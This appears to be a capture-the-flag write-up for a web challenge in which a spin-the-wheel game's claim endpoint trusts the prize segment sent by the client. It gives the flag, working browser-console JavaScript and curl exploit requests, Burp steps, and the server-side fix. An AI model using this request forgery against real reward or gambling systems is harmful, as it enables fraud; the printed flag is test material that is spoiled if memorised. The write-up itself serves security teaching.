# Spin Your Luck — 100 points

![Points](https://img.shields.io/badge/Points-100-orange)
![Category](https://img.shields.io/badge/Category-Web%20%2F%20Client--trusted%20logic-blue)

## Flag

```
HQ11{e655c7247d9e62cd44004bc5850e2120}
```

## Overview

A spin-the-wheel game whose jackpot could never be won honestly — `jackpotEnabled` was `false` and spins were scripted near-misses. But the server never recorded what a spin landed on, so the claim endpoint trusted whatever the client said it won.

## Approach

1. Note the two endpoints: `POST /api/spins` mints a fresh, single-use `spinId`; `POST /api/claim-jackpot` takes `{spinId, segmentId}` and returns the flag for `GRAND_JACKPOT`. It checks only that the `spinId` is genuine and unused — never what the spin landed on.
2. Run this in the browser console (F12 → Console; type `allow pasting` first if Chrome blocks it):
   ```js
   const { spinId } = await fetch('/api/spins', { method: 'POST' }).then(r => r.json());
   const data = await fetch('/api/claim-jackpot', {
     method: 'POST',
     headers: { 'Content-Type': 'application/json' },
     body: JSON.stringify({ spinId, segmentId: 'GRAND_JACKPOT' })
   }).then(r => r.json());
   console.log(data); // -> contains the flag above
   ```
3. Same exploit in curl:
   ```bash
   curl -s -X POST http://challenge.tcshackquest.com:40121/api/spins
   curl -s -X POST http://challenge.tcshackquest.com:40121/api/claim-jackpot \
     -H 'Content-Type: application/json' \
     -d '{"spinId": "<spinId>", "segmentId": "GRAND_JACKPOT"}'
   ```
4. Same exploit in Burp Repeater: `POST /api/spins`, copy the `spinId`, then `POST /api/claim-jackpot` with that `spinId` and `segmentId: GRAND_JACKPOT`.

## Root cause

Classic client-trusted logic flaw: the win decision was delegated to the browser, and the claim endpoint accepted the client's word. The fix is to record the spin outcome server-side when minting the `spinId`, and have the claim endpoint look it up instead of trusting `segmentId` from the request.

## Screenshots

![Spin Your Luck — the wheel game](assets/screenshot-1.png)
